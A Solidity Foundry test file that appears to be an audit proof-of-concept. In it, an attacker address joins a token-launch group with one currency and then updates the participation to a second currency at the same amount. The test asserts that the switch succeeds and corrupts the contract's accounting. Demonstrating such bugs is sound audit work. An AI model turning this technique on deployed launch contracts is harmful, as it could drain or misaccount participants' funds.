// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_175_L08_r1 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    bytes32 internal constant USER_ID = bytes32(uint256(1));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);

        _setupLaunchGroup();
        MockERC20 currencyB = new MockERC20();
        _enableCurrency(address(currencyB));

        currency.transfer(attacker, 2000e18);
        currencyB.transfer(attacker, 2000e18);

        bytes32 partA = keccak256("partA");
        _participate(attacker, partA, address(currency), 1000e18);

        bytes32 partB = keccak256("partB");
        bool ok = _tryUpdate(attacker, partA, partB, address(currencyB), 1000e18);
        assertTrue(ok, "same-amount currency switch should succeed and corrupt accounting");
    }

    function _enableCurrency(address cur) private {
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId, cur, CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true})
        );
    }

    function _participate(address user, bytes32 partId, address cur, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: USER_ID,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: cur,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user);
        IERC20(cur).approve(address(launch), tokenAmount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _tryUpdate(address user, bytes32 prevId, bytes32 newId, address cur, uint256 tokenAmount)
        private
        returns (bool)
    {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: USER_ID,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: cur,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user);
        try launch.updateParticipation(req, sig) {
            return true;
        } catch {
            return false;
        }
    }
}
